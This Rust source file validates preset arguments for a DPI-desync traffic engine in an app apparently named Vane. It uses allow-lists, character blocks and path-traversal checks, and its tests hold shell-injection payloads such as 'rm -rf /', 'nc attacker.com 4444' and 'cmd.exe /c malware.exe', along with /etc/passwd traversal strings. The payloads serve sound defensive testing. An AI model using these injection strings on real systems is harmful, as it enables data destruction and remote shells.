use crate::engine::error::EngineError;

const MAX_ARG_COUNT: usize = 30;
const MAX_ARG_LEN: usize = 128;

const ALLOWED_PREFIXES: &[&str] = &[
    "--filter-tcp=",
    "--filter-udp=",
    "--wf-tcp=",
    "--wf-udp=",
    "--qnum=",
    "--dpi-desync=",
    "--dpi-desync-split-pos=",
    "--dpi-desync-split-seqovl=",
    "--dpi-desync-repeats=",
    "--dpi-desync-fooling=",
    "--dpi-desync-ttl=",
    "--dpi-desync-cutoff=",
    "--dpi-desync-split-http-req=",
    "--dpi-desync-split-tls=",
    "--dpi-desync-badseq-increment=",
    "--dpi-desync-fwmark=",
    "--wssize=",
];

const ALLOWED_EXACT_ARGS: &[&str] = &[
    "--dpi-desync-any-protocol",
    "--dpi-desync-autottl",
    "--debug",
    "--debug2",
];

const FORBIDDEN_CHARS: &[char] = &[
    '&', ';', '|', '`', '$', '<', '>', '\'', '"', '\\', '/', '\n', '\r', '\0',
];

const MAX_HOSTLIST_ARG_LEN: usize = 512;
const FORBIDDEN_HOSTLIST_CHARS: &[char] = &[
    '&', ';', '|', '`', '$', '<', '>', '\'', '"', '\n', '\r', '\0',
];

pub fn validate_preset_args(args: &[String]) -> Result<(), EngineError> {
    if args.len() > MAX_ARG_COUNT {
        return Err(EngineError::InvalidPreset(format!(
            "Argüman sayısı limiti aşıldı: {} > {} (izin verilen maksimum).",
            args.len(),
            MAX_ARG_COUNT
        )));
    }

    for arg in args {
        validate_single_arg(arg)?;
    }

    Ok(())
}

fn is_allowed_hostlist_path(path: &str) -> bool {
    let lower = path.to_ascii_lowercase().replace('\\', "/");
    // Whitelist check: Must end with .txt
    if !lower.ends_with(".txt") {
        return false;
    }
    // Must not contain path traversal
    if lower.contains("..") {
        return false;
    }
    // Whitelist check: Must be a bare .txt filename or reside within a recognized Vane application data directory
    let is_bare_file = !lower.contains('/');
    let is_vane_app_path = lower.contains("/vane/") || lower.starts_with("vane/");
    is_bare_file || is_vane_app_path
}

#[allow(dead_code)]
pub(crate) fn validate_internal_hostlist_path(path: &str) -> Result<(), EngineError> {
    if path.len() > MAX_HOSTLIST_ARG_LEN {
        return Err(EngineError::InvalidPreset(format!(
            "Hostlist path too long ({} > {} limit)",
            path.len(),
            MAX_HOSTLIST_ARG_LEN
        )));
    }
    if path.is_empty() {
        return Err(EngineError::InvalidPreset(
            "Hostlist file path cannot be empty.".into(),
        ));
    }
    for &ch in FORBIDDEN_HOSTLIST_CHARS {
        if path.contains(ch) {
            return Err(EngineError::InvalidPreset(format!(
                "Unsafe character '{:?}' detected in hostlist path: \"{}\"",
                ch,
                sanitize_for_log(path)
            )));
        }
    }
    if path.contains("..") {
        return Err(EngineError::InvalidPreset(format!(
            "Path traversal detected in hostlist path: \"{}\"",
            sanitize_for_log(path)
        )));
    }
    if !is_allowed_hostlist_path(path) {
        return Err(EngineError::InvalidPreset(format!(
            "Hostlist path must be a .txt file under the Vane application data directory: \"{}\"",
            sanitize_for_log(path)
        )));
    }
    Ok(())
}

fn validate_single_arg(arg: &str) -> Result<(), EngineError> {
    if arg.is_empty() {
        return Err(EngineError::InvalidPreset(
            "Empty argument is not accepted.".into(),
        ));
    }

    if arg.starts_with("--hostlist=") || arg.starts_with("--hostlist-exclude=") {
        return Err(EngineError::InvalidPreset(
            "Hostlist path arguments are forbidden in presets and injected internally only.".into(),
        ));
    }

    if arg.len() > MAX_ARG_LEN {
        return Err(EngineError::InvalidPreset(format!(
            "Argüman çok uzun ({} karakter > {} limit): \"{}…\"",
            arg.len(),
            MAX_ARG_LEN,
            arg.chars().take(32).collect::<String>()
        )));
    }

    for &ch in FORBIDDEN_CHARS {
        if arg.contains(ch) {
            return Err(EngineError::InvalidPreset(format!(
                "Güvenli olmayan karakter '{:?}' argümanda tespit edildi: \"{}\"",
                ch,
                sanitize_for_log(arg)
            )));
        }
    }

    let is_allowed = ALLOWED_EXACT_ARGS.contains(&arg)
        || ALLOWED_PREFIXES
            .iter()
            .any(|prefix| arg.starts_with(prefix));

    if !is_allowed {
        return Err(EngineError::InvalidPreset(format!(
            "Tanınmayan argüman reddedildi: \"{}\". \
             Yalnızca bilinen winws/nfqws parametreleri kabul edilir.",
            sanitize_for_log(arg)
        )));
    }

    if let Some(value) = arg
        .strip_prefix("--wf-tcp=")
        .or_else(|| arg.strip_prefix("--wf-udp="))
        .or_else(|| arg.strip_prefix("--filter-tcp="))
        .or_else(|| arg.strip_prefix("--filter-udp="))
    {
        validate_port_spec(value)?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync-cutoff=") {
        validate_cutoff(value)?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync=") {
        validate_strategy(value)?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync-fooling=") {
        validate_fooling(value)?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync-split-http-req=") {
        validate_legacy_split_selector(value, &["method", "host"])?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync-split-tls=") {
        validate_legacy_split_selector(value, &["sni", "sniext"])?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync-ttl=") {
        validate_number(value, 1, 255, "TTL")?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync-repeats=") {
        validate_number(value, 1, 100, "repeat count")?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync-split-pos=") {
        validate_split_positions(value)?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync-split-seqovl=") {
        validate_number(value, 1, 65_535, "split seqovl")?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync-badseq-increment=") {
        validate_badseq_increment(value)?;
    } else if let Some(value) = arg.strip_prefix("--wssize=") {
        validate_number(value, 1, 16_777_216, "TCP window")?;
    } else if let Some(value) = arg.strip_prefix("--qnum=") {
        validate_number(value, 0, 65_535, "queue number")?;
    } else if let Some(value) = arg.strip_prefix("--dpi-desync-fwmark=") {
        validate_fwmark(value)?;
    }

    Ok(())
}

fn validate_badseq_increment(value: &str) -> Result<(), EngineError> {
    let parsed = value.parse::<i32>().map_err(|_| {
        EngineError::InvalidPreset("badseq-increment must be a non-zero integer.".into())
    })?;
    if parsed == 0 {
        return Err(EngineError::InvalidPreset(
            "badseq-increment cannot be zero.".into(),
        ));
    }
    Ok(())
}

fn validate_fwmark(value: &str) -> Result<(), EngineError> {
    if value.is_empty() {
        return Err(EngineError::InvalidPreset("fwmark cannot be empty.".into()));
    }
    let (radix, clean) = if let Some(hex) = value.strip_prefix("0x") {
        (16, hex)
    } else {
        (10, value)
    };
    u32::from_str_radix(clean, radix).map_err(|_| {
        EngineError::InvalidPreset("fwmark must be a valid 32-bit integer or hex.".into())
    })?;
    Ok(())
}

fn validate_number(
    value: &str,
    minimum: u32,
    maximum: u32,
    label: &str,
) -> Result<(), EngineError> {
    let parsed = value
        .parse::<u32>()
        .map_err(|_| EngineError::InvalidPreset(format!("{label} must be an integer.")))?;
    if !(minimum..=maximum).contains(&parsed) {
        return Err(EngineError::InvalidPreset(format!(
            "{label} must be between {minimum} and {maximum}."
        )));
    }
    Ok(())
}

fn validate_port_spec(value: &str) -> Result<(), EngineError> {
    if value.is_empty() {
        return Err(EngineError::InvalidPreset(
            "Port list cannot be empty.".into(),
        ));
    }
    for token in value.split(',') {
        if let Some((start, end)) = token.split_once('-') {
            let start = start
                .parse::<u16>()
                .map_err(|_| EngineError::InvalidPreset("Port range is invalid.".into()))?;
            let end = end
                .parse::<u16>()
                .map_err(|_| EngineError::InvalidPreset("Port range is invalid.".into()))?;
            if start == 0 || start > end {
                return Err(EngineError::InvalidPreset(
                    "Port range is outside 1-65535 or reversed.".into(),
                ));
            }
        } else {
            let port = token.parse::<u16>().map_err(|_| {
                EngineError::InvalidPreset("Port must be an integer between 1 and 65535.".into())
            })?;
            if port == 0 {
                return Err(EngineError::InvalidPreset("Port 0 is not accepted.".into()));
            }
        }
    }
    Ok(())
}

fn validate_cutoff(value: &str) -> Result<(), EngineError> {
    let (kind, number) = value.split_at(
        value
            .char_indices()
            .nth(1)
            .map(|(index, _)| index)
            .unwrap_or(value.len()),
    );
    if !matches!(kind, "n" | "d" | "s") {
        return Err(EngineError::InvalidPreset(
            "Desync cutoff must start with n, d, or s.".into(),
        ));
    }
    validate_number(number, 1, 1_000_000, "desync cutoff")
}

fn validate_split_positions(value: &str) -> Result<(), EngineError> {
    const MARKERS: &[&str] = &[
        "method", "host", "endhost", "sld", "endsld", "midsld", "sniext",
    ];
    if value.is_empty() {
        return Err(EngineError::InvalidPreset(
            "Split position cannot be empty.".into(),
        ));
    }
    for token in value.split(',') {
        if let Ok(position) = token.parse::<i32>() {
            if position == 0 || !(-65_535..=65_535).contains(&position) {
                return Err(EngineError::InvalidPreset(
                    "Numeric split position must be between -65535 and 65535, excluding zero."
                        .into(),
                ));
            }
            continue;
        }
        let marker_end = token.find(['+', '-']).unwrap_or(token.len());
        let (marker, offset) = token.split_at(marker_end);
        if !MARKERS.contains(&marker) {
            return Err(EngineError::InvalidPreset(
                "Split position contains an unsupported marker.".into(),
            ));
        }
        if !offset.is_empty()
            && (offset.len() == 1
                || offset[1..].parse::<u16>().is_err()
                || !matches!(offset.as_bytes()[0], b'+' | b'-'))
        {
            return Err(EngineError::InvalidPreset(
                "Split marker offset must use +N or -N.".into(),
            ));
        }
    }
    Ok(())
}

fn validate_strategy(value: &str) -> Result<(), EngineError> {
    use crate::config::validator::{DesyncMethod, MAX_DESYNC_METHODS};
    use std::collections::HashSet;

    if value.is_empty() {
        return Err(EngineError::InvalidPreset(
            "Desync strategy cannot be empty.".into(),
        ));
    }
    let raw_methods: Vec<&str> = value.split(',').map(str::trim).collect();
    if raw_methods.len() > MAX_DESYNC_METHODS {
        return Err(EngineError::InvalidPreset(format!(
            "Too many desync methods ({} > {MAX_DESYNC_METHODS}).",
            raw_methods.len()
        )));
    }
    let mut parsed = Vec::with_capacity(raw_methods.len());
    let mut seen = HashSet::new();
    for raw in &raw_methods {
        let method = DesyncMethod::parse(raw).ok_or_else(|| {
            EngineError::InvalidPreset(format!(
                "Desync strategy '{raw}' is not supported by the bundled engine."
            ))
        })?;
        if method == DesyncMethod::NoneMethod && raw_methods.len() > 1 {
            return Err(EngineError::InvalidPreset(
                "Desync method 'none' cannot be combined with other methods.".into(),
            ));
        }
        if !seen.insert(method.clone()) {
            return Err(EngineError::InvalidPreset(format!(
                "Duplicate desync method '{raw}'."
            )));
        }
        parsed.push(method);
    }
    for i in 0..parsed.len().saturating_sub(1) {
        if parsed[i].phase() > parsed[i + 1].phase() {
            return Err(EngineError::InvalidPreset(format!(
                "Invalid desync phase ordering: '{}' precedes '{}'.",
                raw_methods[i],
                raw_methods[i + 1]
            )));
        }
    }
    Ok(())
}

fn validate_fooling(value: &str) -> Result<(), EngineError> {
    const MODES: &[&str] = &[
        "none",
        "md5sig",
        "badseq",
        "badsum",
        "datanoack",
        "ts",
        "hopbyhop",
        "hopbyhop2",
    ];
    if value.is_empty() || value.split(',').any(|mode| !MODES.contains(&mode)) {
        return Err(EngineError::InvalidPreset(
            "Fooling mode is not supported by the bundled engine.".into(),
        ));
    }
    Ok(())
}

fn validate_legacy_split_selector(value: &str, allowed: &[&str]) -> Result<(), EngineError> {
    if allowed.contains(&value) {
        Ok(())
    } else {
        Err(EngineError::InvalidPreset(
            "Split selector is not supported by the bundled engine.".into(),
        ))
    }
}

fn sanitize_for_log(s: &str) -> String {
    s.chars()
        .take(48)
        .map(|c| if c.is_control() { '?' } else { c })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_valid_args_pass() {
        let args = vec![
            "--wf-tcp=80,443".to_string(),
            "--dpi-desync=fake".to_string(),
            "--dpi-desync-autottl".to_string(),
            "--wssize=1300".to_string(),
            "--filter-tcp=80".to_string(),
            "--qnum=200".to_string(),
            "--dpi-desync-split-seqovl=2".to_string(),
            "--dpi-desync-badseq-increment=-1000".to_string(),
        ];
        assert!(validate_preset_args(&args).is_ok());
    }

    #[test]
    fn test_shell_injection_rejected() {
        let payloads = vec![
            "--dpi-desync=fake && cmd.exe /c malware.exe",
            "--mss=1300; rm -rf /",
            "--wf-tcp=80|nc attacker.com 4444",
            "--dpi-desync=`whoami`",
            "--mss=$(evil)",
        ];
        for payload in payloads {
            let args = vec![payload.to_string()];
            assert!(
                validate_preset_args(&args).is_err(),
                "Injection geçmemeli: {}",
                payload
            );
        }
    }

    #[test]
    fn test_unknown_arg_rejected() {
        let args = vec!["--unknown-flag=value".to_string()];
        assert!(validate_preset_args(&args).is_err());
    }

    #[test]
    fn test_empty_arg_rejected() {
        let args = vec!["".to_string()];
        assert!(validate_preset_args(&args).is_err());
    }

    #[test]
    fn test_too_many_args_rejected() {
        let args: Vec<String> = (0..=MAX_ARG_COUNT)
            .map(|_| "--dpi-desync-autottl".to_string())
            .collect();
        assert!(validate_preset_args(&args).is_err());
    }

    #[test]
    fn test_arg_too_long_rejected() {
        let long_arg = format!("--dpi-desync={}", "x".repeat(MAX_ARG_LEN));
        let args = vec![long_arg];
        assert!(validate_preset_args(&args).is_err());
    }

    #[test]
    fn long_multibyte_arg_is_rejected_without_panicking() {
        let args = vec![format!("--dpi-desync={}", "ş".repeat(80))];
        assert!(validate_preset_args(&args).is_err());
    }

    #[test]
    fn exact_flags_reject_appended_text() {
        for arg in [
            "--debuganything",
            "--windivertanything",
            "--dpi-desync-any-protocol=true",
        ] {
            assert!(
                validate_preset_args(&[arg.to_string()]).is_err(),
                "invalid exact flag passed: {arg}"
            );
        }
    }

    #[test]
    fn semantic_values_are_checked() {
        for arg in [
            "--wf-tcp=0",
            "--wf-udp=70000",
            "--bind-addr=not-an-ip",
            "--dpi-desync-ttl=999",
        ] {
            assert!(
                validate_preset_args(&[arg.to_string()]).is_err(),
                "invalid value passed: {arg}"
            );
        }
    }

    #[test]
    fn test_path_traversal_rejected() {
        let payloads = vec![
            "../../../etc/passwd",
            "--hostlist=../../../etc/passwd",
            "--hostlist=..\\..\\Windows\\win.ini",
        ];
        for payload in payloads {
            let args = vec![payload.to_string()];
            assert!(
                validate_preset_args(&args).is_err(),
                "Path traversal did not fail: {}",
                payload
            );
        }

        let blocked_system_hostlist = vec!["--hostlist=C:/Windows/win.ini".to_string()];
        assert!(validate_preset_args(&blocked_system_hostlist).is_err());
        let preset_hostlist =
            vec!["--hostlist=/home/user/.local/share/vane/whitelist.txt".to_string()];
        assert!(validate_preset_args(&preset_hostlist).is_err());
        assert!(
            validate_internal_hostlist_path("/home/user/.local/share/vane/whitelist.txt").is_ok()
        );
        assert!(validate_internal_hostlist_path("../etc/passwd").is_err());
        assert!(validate_internal_hostlist_path("C:/Windows/win.ini").is_err());
    }

    #[test]
    fn raw_windivert_and_file_read_args_are_rejected() {
        for arg in [
            "--windivert",
            "--windivert=filter",
            "--wf-raw=@secret.txt",
            "--filter-raw=@secret.txt",
            "tcp.DstPort==443",
            "udp.DstPort==443",
            "icmp.Type==8",
            "--dpi-desync-split-seqovl=0",
            "--dpi-desync-badseq-increment=0",
            "--dpi-desync-badseq-increment=@file",
        ] {
            assert!(
                validate_preset_args(&[arg.to_string()]).is_err(),
                "forbidden arg unexpectedly passed: {arg}"
            );
        }
    }

    #[test]
    fn test_linux_qnum_arg_passes() {
        let args = vec!["--qnum=200".to_string()];
        assert!(validate_preset_args(&args).is_ok());
    }

    #[test]
    fn test_fwmark_arg_passes() {
        assert!(validate_preset_args(&["--dpi-desync-fwmark=0x40000000".to_string()]).is_ok());
        assert!(validate_preset_args(&["--dpi-desync-fwmark=1073741824".to_string()]).is_ok());
        assert!(validate_preset_args(&["--dpi-desync-fwmark=invalid".to_string()]).is_err());
    }

    #[test]
    fn preset_hostlist_args_with_traversal_or_unknown_are_rejected() {
        let bad_args = vec![
            "--hostlist=../list.txt".to_string(),
            "--wl=example.com".to_string(),
        ];
        assert!(validate_preset_args(&bad_args).is_err());
    }

    #[test]
    fn unsupported_tpws_and_ipset_args_are_rejected() {
        for arg in ["--socks=127.0.0.1:1080", "--ipset=targets.txt"] {
            assert!(
                validate_preset_args(&[arg.to_string()]).is_err(),
                "unsupported feature was accepted: {arg}"
            );
        }
    }

    use proptest::prelude::*;

    proptest! {
        #[test]
        fn preset_hostlist_with_traversal_is_always_rejected(s in "[a-zA-Z0-9_/\\\\]{0,10}\\.\\.[a-zA-Z0-9_/\\\\]{0,10}") {
            let arg = format!("--hostlist={}", s);
            let result = validate_single_arg(&arg);
            assert!(result.is_err(), "Preset hostlist traversal unexpectedly passed: {}", s);
        }

        #[test]
        fn preset_whitelist_is_always_rejected(s in "[a-zA-Z0-9_-]{1,20}(\\.[a-zA-Z0-9_-]{1,20})*") {
            let arg = format!("--wl={}", s);
            let result = validate_single_arg(&arg);
            assert!(result.is_err(), "Preset whitelist unexpectedly passed: {}", s);
        }
    }
}
